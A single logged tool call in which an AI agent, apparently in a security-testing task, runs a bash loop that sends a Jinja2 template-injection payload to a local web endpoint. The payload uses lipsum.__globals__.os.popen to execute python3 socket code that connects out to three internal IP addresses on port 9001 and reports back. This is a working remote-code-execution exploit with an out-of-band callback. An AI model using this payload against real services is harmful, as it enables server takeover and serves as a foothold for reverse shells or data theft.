# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"从容器内通过 python3 向三个候选地址发起回连, 逐个核对监听端是否收到连接与载荷","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\nL=/tmp/oob_events.log\nfor ip in 192.168.107.77 172.18.0.1 172.17.0.1; do\n  cat \u003e /tmp/pl.txt \u003c\u003cEOF\nlipsum.__globals__.os.popen(\"python3 -c 'import socket;s=socket.socket();s.settimeout(3);s.connect((\\\"$ip\\\",9001));s.send(b\\\"CONTAINER-OOB-$ip\\\");s.close()'\").read()|length\nEOF\n  code=$(curl -s -o /tmp/pl.html -w '%{http_code}' -G --data-urlencode 'term@/tmp/pl.txt' \"$U\")\n  echo \"--- target $ip: status=$code data_rows=$(( $(grep -c '\u003ctr\u003e' /tmp/pl.html || true) - 1 ))\"\n  sleep 0.7\n  echo \"log_tail: $(tail -n 2 $L | tr '\\n' '|')\"\ndone\necho '=== full listener events ==='\ncat $L","timeout":90},"identifier":"container_oob_attempts"}
```

